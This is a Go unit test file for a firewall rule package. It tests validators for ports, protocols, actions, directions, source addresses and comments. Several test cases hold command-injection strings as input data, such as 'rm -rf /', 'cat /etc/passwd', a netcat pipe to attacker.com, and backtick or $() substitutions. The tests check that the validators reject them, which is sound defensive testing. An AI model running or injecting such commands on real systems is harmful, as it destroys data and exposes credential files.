package firewall

import (
	"strings"
	"testing"
)

func TestAction_Valid(t *testing.T) {
	tests := []struct {
		name    string
		action  Action
		wantOK  bool
	}{
		{"allow", ActionAllow, true},
		{"deny", ActionDeny, true},
		{"reject", ActionReject, true},
		{"limit", ActionLimit, true},
		{"block", Action("block"), false},
		{"", Action(""), false},
		{"shell command", Action("allow; rm -rf /"), false},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			if got := tt.action.Valid(); got != tt.wantOK {
				t.Errorf("Action(%q).Valid() = %v, want %v", tt.action, got, tt.wantOK)
			}
		})
	}
}

func TestDirection_Valid(t *testing.T) {
	tests := []struct {
		name     string
		dir      Direction
		wantOK   bool
	}{
		{"in", DirectionIn, true},
		{"out", DirectionOut, true},
		{"both", Direction("both"), false},
		{"", Direction(""), false},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			if got := tt.dir.Valid(); got != tt.wantOK {
				t.Errorf("Direction(%q).Valid() = %v, want %v", tt.dir, got, tt.wantOK)
			}
		})
	}
}

func TestValidatePort(t *testing.T) {
	tests := []struct {
		name    string
		port    string
		wantErr bool
	}{
		{"single port 80", "80", false},
		{"single port 22", "22", false},
		{"single port 8080", "8080", false},
		{"min port", "1", false},
		{"max port", "65535", false},
		{"port 0", "0", true},
		{"port 65536", "65536", true},
		{"port -1", "-1", true},
		{"range 8000:8100", "8000:8100", false},
		{"range 1:65535", "1:65535", false},
		{"range bad start", "0:80", true},
		{"range bad end", "80:99999", true},
		{"range inverted", "8100:8000", true},
		{"list 80,443", "80,443", false},
		{"list 80,443,8080", "80,443,8080", false},
		{"list with spaces", "80, 443", false},
		{"list with spaces and trim", " 80 , 443 ", false},
		{"list double comma", "80,,443", true},
		{"list trailing comma", "80,", true},
		{"list leading comma", ",80", true},
		{"empty", "", true},
		{"non-numeric", "abc", true},
		{"shell injection", "80; rm -rf /", true},
		{"shell injection 2", "80 && cat /etc/passwd", true},
		{"shell injection 3", "80 | nc attacker.com", true},
		{"backtick", "`whoami`", true},
		{"dollar", "$(whoami)", true},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			err := ValidatePort(tt.port)
			if (err != nil) != tt.wantErr {
				t.Errorf("ValidatePort(%q) error = %v, wantErr %v", tt.port, err, tt.wantErr)
			}
		})
	}
}

func TestValidateProtocol(t *testing.T) {
	tests := []struct {
		name    string
		proto   string
		wantErr bool
	}{
		{"tcp", "tcp", false},
		{"TCP", "TCP", false},
		{"udp", "udp", false},
		{"UDP", "UDP", false},
		{"icmp", "icmp", true},
		{"tcpudp", "tcpudp", true},
		{"", "", true},
		{"shell injection", "tcp; rm -rf /", true},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			err := ValidateProtocol(tt.proto)
			if (err != nil) != tt.wantErr {
				t.Errorf("ValidateProtocol(%q) error = %v, wantErr %v", tt.proto, err, tt.wantErr)
			}
		})
	}
}

func TestValidateAction(t *testing.T) {
	tests := []struct {
		name    string
		action  Action
		wantErr bool
	}{
		{"allow", "allow", false},
		{"deny", "deny", false},
		{"reject", "reject", false},
		{"limit", "limit", false},
		{"block", "block", true},
		{"", "", true},
		{"shell injection", "allow; rm -rf /", true},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			err := ValidateAction(tt.action)
			if (err != nil) != tt.wantErr {
				t.Errorf("ValidateAction(%q) error = %v, wantErr %v", tt.action, err, tt.wantErr)
			}
		})
	}
}

func TestValidateDirection(t *testing.T) {
	tests := []struct {
		name    string
		dir     Direction
		wantErr bool
	}{
		{"in", "in", false},
		{"out", "out", false},
		{"both", "both", true},
		{"", "", true},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			err := ValidateDirection(tt.dir)
			if (err != nil) != tt.wantErr {
				t.Errorf("ValidateDirection(%q) error = %v, wantErr %v", tt.dir, err, tt.wantErr)
			}
		})
	}
}

func TestValidateSource(t *testing.T) {
	tests := []struct {
		name    string
		source  string
		wantErr bool
	}{
		{"any", "any", false},
		{"ANY", "ANY", false},
		{"Any", "Any", false},
		{"ipv4", "192.168.1.1", false},
		{"ipv4 cidr", "192.168.1.0/24", false},
		{"ipv4 full cidr", "192.168.1.0/32", false},
		{"ipv6", "::1", false},
		{"ipv6 cidr", "::/0", false},
		{"ipv6 cidr 2", "2001:db8::/32", false},
		{"empty", "", true},
		{"invalid ip", "not-an-ip", true},
		{"invalid cidr", "192.168.1.0/99", true},
		{"shell injection", "any; rm -rf /", true},
		{"shell injection 2", "192.168.1.0/24 && cat /etc/passwd", true},
		{"backtick", "`whoami`", true},
		{"dollar", "$(whoami)", true},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			err := ValidateSource(tt.source)
			if (err != nil) != tt.wantErr {
				t.Errorf("ValidateSource(%q) error = %v, wantErr %v", tt.source, err, tt.wantErr)
			}
		})
	}
}

func TestValidateComment(t *testing.T) {
	tests := []struct {
		name    string
		comment string
		wantErr bool
	}{
		{"short", "SSH port", false},
		{"empty", "", false},
		{"max 255", strings.Repeat("a", 255), false},
		{"256 chars", strings.Repeat("a", 256), true},
		{"long", strings.Repeat("a", 1000), true},
		{"255 russian chars", strings.Repeat("привет", 42) + "при", false},
		{"256 russian chars", strings.Repeat("привет", 42) + "прив", true},
		{"with special chars", "SSH # port [test]", false},
		{"with newlines", "SSH\nport", false},
		{"shell injection", "allow; rm -rf /", false},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			err := ValidateComment(tt.comment)
			if (err != nil) != tt.wantErr {
				t.Errorf("ValidateComment(%q) error = %v, wantErr %v", tt.comment, err, tt.wantErr)
			}
		})
	}
}

func TestRuleCreateRequest_Validate(t *testing.T) {
	tests := []struct {
		name    string
		req     RuleCreateRequest
		wantErr bool
	}{
		{
			name:    "valid TCP rule",
			req:     RuleCreateRequest{Port: "80", Protocol: "tcp", Action: "allow", Direction: "in", Source: "any", Comment: "HTTP"},
			wantErr: false,
		},
		{
			name:    "valid UDP rule",
			req:     RuleCreateRequest{Port: "53", Protocol: "udp", Action: "allow", Direction: "in", Source: "192.168.1.0/24", Comment: "DNS"},
			wantErr: false,
		},
		{
			name:    "valid range port",
			req:     RuleCreateRequest{Port: "8000:8100", Protocol: "tcp", Action: "deny", Direction: "out", Source: "any", Comment: ""},
			wantErr: false,
		},
		{
			name:    "valid list ports",
			req:     RuleCreateRequest{Port: "80,443,8080", Protocol: "tcp", Action: "allow", Direction: "in", Source: "any", Comment: ""},
			wantErr: false,
		},
		{
			name:    "invalid port 0",
			req:     RuleCreateRequest{Port: "0", Protocol: "tcp", Action: "allow", Direction: "in", Source: "any", Comment: ""},
			wantErr: true,
		},
		{
			name:    "invalid port 70000",
			req:     RuleCreateRequest{Port: "70000", Protocol: "tcp", Action: "allow", Direction: "in", Source: "any", Comment: ""},
			wantErr: true,
		},
		{
			name:    "invalid protocol",
			req:     RuleCreateRequest{Port: "80", Protocol: "icmp", Action: "allow", Direction: "in", Source: "any", Comment: ""},
			wantErr: true,
		},
		{
			name:    "invalid action",
			req:     RuleCreateRequest{Port: "80", Protocol: "tcp", Action: "block", Direction: "in", Source: "any", Comment: ""},
			wantErr: true,
		},
		{
			name:    "invalid direction",
			req:     RuleCreateRequest{Port: "80", Protocol: "tcp", Action: "allow", Direction: "both", Source: "any", Comment: ""},
			wantErr: true,
		},
		{
			name:    "invalid source",
			req:     RuleCreateRequest{Port: "80", Protocol: "tcp", Action: "allow", Direction: "in", Source: "not-an-ip", Comment: ""},
			wantErr: true,
		},
		{
			name:    "empty source",
			req:     RuleCreateRequest{Port: "80", Protocol: "tcp", Action: "allow", Direction: "in", Source: "", Comment: ""},
			wantErr: true,
		},
		{
			name:    "too long comment",
			req:     RuleCreateRequest{Port: "80", Protocol: "tcp", Action: "allow", Direction: "in", Source: "any", Comment: strings.Repeat("a", 256)},
			wantErr: true,
		},
		{
			name:    "shell injection in port",
			req:     RuleCreateRequest{Port: "80; rm -rf /", Protocol: "tcp", Action: "allow", Direction: "in", Source: "any", Comment: ""},
			wantErr: true,
		},
		{
			name:    "shell injection in source",
			req:     RuleCreateRequest{Port: "80", Protocol: "tcp", Action: "allow", Direction: "in", Source: "any; rm -rf /", Comment: ""},
			wantErr: true,
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			err := tt.req.Validate()
			if (err != nil) != tt.wantErr {
				t.Errorf("RuleCreateRequest.Validate() error = %v, wantErr %v", err, tt.wantErr)
			}
		})
	}
}
